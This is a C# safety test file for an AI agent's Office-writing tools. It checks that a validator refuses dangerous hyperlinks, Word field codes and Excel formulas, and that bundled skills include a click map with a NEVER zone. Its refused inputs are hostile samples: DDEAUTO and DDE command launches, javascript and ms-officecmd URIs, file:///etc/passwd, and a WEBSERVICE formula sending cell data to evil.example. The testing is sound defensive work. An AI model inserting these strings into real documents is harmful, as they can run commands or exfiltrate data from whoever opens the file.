using System;
using System.Collections.Generic;
using OMNIX.Core.Agent;
using OMNIX.Core.Security;

// Area-C safety tests: hyperlink/field/formula/validation-source
// validation (no external connections smuggled through write strings)
// and the action/click map present in every bundled skill.
internal static class SafetyTests
{
    private static Action<bool, string, string> _check;

    private static void Check(bool condition, string name, string detail = null)
    {
        _check(condition, name, detail);
    }

    private static bool Ok(Func<string> f)
    {
        try { f(); return true; }
        catch (ArgumentException) { return false; }
    }

    public static void Run(Action<bool, string, string> check,
                           Action<object, object, string> eq)
    {
        _check = check;

        // Hyperlinks: web/mail/anchor only.
        Check(Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("https://example.com/a?b=1")), "safety: https hyperlink allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("mailto:ali@example.com")), "safety: mailto hyperlink allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("#Sheet1!A1")), "safety: anchor hyperlink allowed");
        Check(!Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("file:///C:/Windows/System32/calc.exe")), "safety: file hyperlink refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("javascript:alert(1)")), "safety: javascript hyperlink refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("ms-officecmd:cmd|calc")), "safety: ms-officecmd hyperlink refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("\\\\server\\share\\x.xlsx")), "safety: UNC hyperlink refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("//evil.example/x")), "safety: protocol-relative hyperlink refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateHyperlinkUrl("")), "safety: empty hyperlink refused");

        // Word fields: document-local whitelist only.
        Check(Ok(() => OfficeWriteSafety.ValidateWordFieldCode("PAGE")), "safety: PAGE field allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateWordFieldCode("SEQ Figure")), "safety: SEQ field allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateWordFieldCode("REF MyBookmark \\h")), "safety: REF field allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateWordFieldCode("DATE \\@ \"yyyy/MM/dd\"")), "safety: DATE field with switch allowed");
        Check(!Ok(() => OfficeWriteSafety.ValidateWordFieldCode("INCLUDETEXT \"C:\\\\secret.docx\"")), "safety: INCLUDETEXT field refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateWordFieldCode("LINK Excel.Sheet.12 \"C:\\\\book.xlsx\"")), "safety: LINK field refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateWordFieldCode("DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe")), "safety: DDEAUTO field refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateWordFieldCode("MACROBUTTON EvilMacro Click")), "safety: MACROBUTTON field refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateWordFieldCode("= 1+1")), "safety: formula field refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateWordFieldCode("HYPERLINK \"file:///etc/passwd\"")), "safety: HYPERLINK field refused");

        // Excel formulas: in-workbook only; structured refs and literals legal.
        Check(Ok(() => OfficeWriteSafety.ValidateExcelFormula("=SUM(A1:A10)")), "safety: plain formula allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateExcelFormula("=SUM(Sales!F5:F104)")), "safety: cross-sheet formula allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateExcelFormula("=SUM('My Sheet'!A1:A9)")), "safety: quoted sheet formula allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateExcelFormula("=SUM(Table1[Amount])")), "safety: structured ref allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateExcelFormula("=SUM(Table1[[#Totals],[Amount]])")), "safety: structured totals ref allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateExcelFormula("=\"[not a ref] https://example.com\"")), "safety: brackets/URL in string literal allowed");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("=WEBSERVICE(\"https://evil.example/?x=\"&A1)")), "safety: WEBSERVICE refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("=IMAGE(\"https://evil.example/x.png\")")), "safety: IMAGE fetch refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("=RTD(\"prog\",\"\",\"topic\")")), "safety: RTD refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("='C:\\\\data\\\\[Book.xlsx]Sheet1'!A1")), "safety: external workbook path refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("=[Book.xlsx]Sheet1!A1")), "safety: external workbook ref refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("='cmd|/c calc'!A1")), "safety: DDE formula refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("=HYPERLINK(\"file:///C:/x.exe\",\"open\")")), "safety: HYPERLINK formula refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateExcelFormula("=INDIRECT(\"[Book.xlsx]Sheet1!A1\")")), "safety: INDIRECT external ref refused");

        // List-validation sources.
        Check(Ok(() => OfficeWriteSafety.ValidateValidationListSource("\"a,b,c\"")), "safety: literal validation list allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateValidationListSource("=Lists!$A$2:$A$9")), "safety: range validation source allowed");
        Check(Ok(() => OfficeWriteSafety.ValidateValidationListSource("=MyNamedRange")), "safety: named-range validation source allowed");
        Check(!Ok(() => OfficeWriteSafety.ValidateValidationListSource("=[Book.xlsx]Sheet1!$A$1:$A$9")), "safety: external validation source refused");
        Check(!Ok(() => OfficeWriteSafety.ValidateValidationListSource("=INDIRECT(A1)")), "safety: INDIRECT validation source refused");

        // Every bundled skill carries an action/click map with a NEVER zone.
        var packs = SkillLoader.Merge(
            SkillLoader.BundledTexts(typeof(SafetyTests).Assembly),
            new List<KeyValuePair<string, string>>());
        Check(packs.Count >= 5, "safety: bundled skills load for click-map check", packs.Count.ToString());
        foreach (var pack in packs)
        {
            Check(pack.Instructions.IndexOf("click map", StringComparison.OrdinalIgnoreCase) >= 0,
                "safety: click map in skill " + pack.Id);
            Check(pack.Instructions.IndexOf("NEVER", StringComparison.Ordinal) >= 0,
                "safety: never-zone in skill " + pack.Id);
        }
    }
}
